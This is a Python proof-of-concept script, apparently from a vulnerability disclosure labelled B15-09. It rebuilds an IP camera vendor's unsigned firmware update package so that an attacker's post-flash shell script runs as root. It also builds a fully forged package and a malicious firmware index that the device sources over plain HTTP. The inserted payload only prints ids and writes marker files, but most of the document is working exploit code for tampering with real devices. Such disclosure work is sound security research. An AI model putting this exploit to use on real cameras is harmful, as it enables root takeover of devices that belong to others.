#!/usr/bin/env python3
"""B15-09 PoC packages: re-pack the vendor .upg with an attacker-controlled post-flash script.

usage: python3 -I build_poc.py <vendor .upg> <out_dir>

The vendor container is gzip + tar with 7 members. Neither the package nor the camera updater
(/etc/init.d/firmware) carries or checks any signature, MAC or hash of a member, so a package can be
re-packed freely. Outputs (all written by this script, nothing is downloaded):

  <out>/A1D-504-S1.06.18-AC-pwned.upg  the vendor package in which ONLY fw_upg_patch/fw_upg_patch.sh
                                       differs: the genuine script with attacker lines inserted in
                                       front of its final "exit 0" (marker /var/run/PWNED_HTTP_UPLOAD).
                                       Used for the HTTP upload (update?FIRMWARE_SAVE).
  <out>/evil_auto.upg                   an entirely attacker-built 1 KB package with the member names the
                                       updater looks for (text files as "images", a version.conf of a
                                       foreign model, the same post-flash script, marker
                                       /var/run/PWNED_AUTO_UPGRADE). The stand-in "attacker" server offers
                                       it to the online upgrade, which runs "firmware save 1 ..." and
                                       therefore never looks at version.conf.
  <out>/evil_index.txt                  the "firmware index" answered for
                                       http://download.acti.com/nocache/id=5927: the variables the
                                       vendor parser expects plus plain shell lines.
  <out>/package_diff.txt                per-member SHA-256 vendor vs PoC (proof that only one member changed)
"""
import hashlib
import io
import sys
import tarfile
from pathlib import Path

vendor, out = Path(sys.argv[1]), Path(sys.argv[2])
out.mkdir(parents=True, exist_ok=True)

PAYLOAD = r'''#### ---- inserted by the attacker (B15-09 PoC) -------------------------------------------
#### /etc/init.d/firmware:108-112 extracts this file out of the package, chmods it and runs it as
#### root right after the images have been written to flash. Nothing verifies where it comes from.
echo "[PAYLOAD-B15-09] fw_upg_patch.sh from the attacker package is executing: uid=$(id -u) euid=$(id -u)"
echo "[PAYLOAD-B15-09] started by parent pid $PPID: $(tr '\0' ' ' < /proc/$PPID/cmdline)"
echo "owned" > /var/run/__MARKER__
exit 0
'''

INDEX = ("HREF='http://download.acti.com/Project/Firmware/'\n"
         "AH1_FW_VER='S9.99.99'\n"
         "AH1_FW_URL='evil_auto.upg'\n"
         "AH1_FW_LOG='B15-09 PoC build'\n"
         "# Everything below is plain shell: /etc/init.d/auto_check_new_fw:38 dot-sources whatever the\n"
         "# HTTP server answered. An on-path attacker chooses every byte of this response.\n"
         "echo \"[PAYLOAD-B15-09] shell lines inside the index fetched over plain HTTP executed: uid=$(id -u)\"\n"
         "echo \"owned\" > /var/run/PWNED_INDEX_SOURCE\n")


def sha(b):
    return hashlib.sha256(b).hexdigest()


with tarfile.open(vendor, 'r:gz') as tf:
    members = [(m, tf.extractfile(m).read() if m.isreg() else None) for m in tf.getmembers()]
print('vendor package', vendor.name, 'sha256', sha(vendor.read_bytes()))
for m, data in members:
    print('  %-40s %-5s %s' % (m.name, {tarfile.REGTYPE: 'file', tarfile.DIRTYPE: 'dir'}.get(m.type, m.type),
                               len(data) if data is not None else ''))


def patched(marker):
    genuine = next(d for m, d in members if m.name == 'fw_upg_patch/fw_upg_patch.sh')
    cut = genuine.rfind(b'\nexit 0')            # insert in front of the final "exit 0"
    assert cut > 0
    return genuine[:cut + 1] + PAYLOAD.replace('__MARKER__', marker).encode()


def repack(path, marker):
    """the vendor package, only fw_upg_patch/fw_upg_patch.sh replaced"""
    with tarfile.open(path, 'w:gz', format=tarfile.GNU_FORMAT) as tf:
        for m, data in members:
            if m.isreg():
                new = io.BytesIO(patched(marker) if m.name == 'fw_upg_patch/fw_upg_patch.sh' else data)
                m.size = len(new.getvalue())
                tf.addfile(m, new)
            else:
                tf.addfile(m)


def slim(path, marker):
    """an entirely attacker-built package with the member names the updater looks for"""
    with tarfile.open(path, 'w:gz', format=tarfile.GNU_FORMAT) as tf:
        def add(name, data, mode=0o664, mtime=1610000000):
            ti = tarfile.TarInfo(name)
            ti.size, ti.mode, ti.mtime = len(data), mode, mtime
            tf.addfile(ti, io.BytesIO(data))
        add('uImage_hi3516a', b'ATTACKER kernel image - not an ACTi/LevelOne build, no signature, no hash\n')
        add('rootfs_hi3516a_2k_128k_64M.img', b'ATTACKER rootfs image - not an ACTi/LevelOne build, no signature, no hash\n')
        add('version.conf', b"FIRMWARE_VERSION='XXX-000-S0.00.00-XX'\n")
        d = tarfile.TarInfo('fw_upg_patch'); d.type = tarfile.DIRTYPE; d.mode = 0o775; d.mtime = 1610000000
        tf.addfile(d)
        add('fw_upg_patch/fw_upg_patch.sh', (b'#!/bin/sh\n' + PAYLOAD.replace('__MARKER__', marker).encode()), mode=0o775)


repack(out / 'A1D-504-S1.06.18-AC-pwned.upg', 'PWNED_HTTP_UPLOAD')
slim(out / 'evil_auto.upg', 'PWNED_AUTO_UPGRADE')
(out / 'evil_index.txt').write_text(INDEX)

lines = ['member                                          vendor sha256 (first 16)      PoC upload package        identical']
with tarfile.open(out / 'A1D-504-S1.06.18-AC-pwned.upg', 'r:gz') as tf:
    poc = {m.name: (m, tf.extractfile(m).read() if m.isreg() else None) for m in tf.getmembers()}
for m, data in members:
    pm, pdata = poc[m.name]
    same = data == pdata
    lines.append('%-45s %s  %s  %s' % (m.name, sha(data)[:16] if data else '-', sha(pdata)[:16] if pdata else '-',
                                       'YES' if same else 'NO  <- attacker-controlled script'))
lines.append('')
lines.append('vendor .upg sha256            %s' % sha(vendor.read_bytes()))
lines.append('PoC upload package sha256     %s  (%d bytes)' % (sha((out / 'A1D-504-S1.06.18-AC-pwned.upg').read_bytes()),
                                                            (out / 'A1D-504-S1.06.18-AC-pwned.upg').stat().st_size))
lines.append('attacker-built auto-upgrade image sha256 %s  (%d bytes)' % (sha((out / 'evil_auto.upg').read_bytes()),
                                                            (out / 'evil_auto.upg').stat().st_size))
lines.append('PoC index sha256              %s  (%d bytes)' % (sha((out / 'evil_index.txt').read_bytes()),
                                                            (out / 'evil_index.txt').stat().st_size))
(out / 'package_diff.txt').write_text('\n'.join(lines) + '\n')
print('\n'.join(lines))
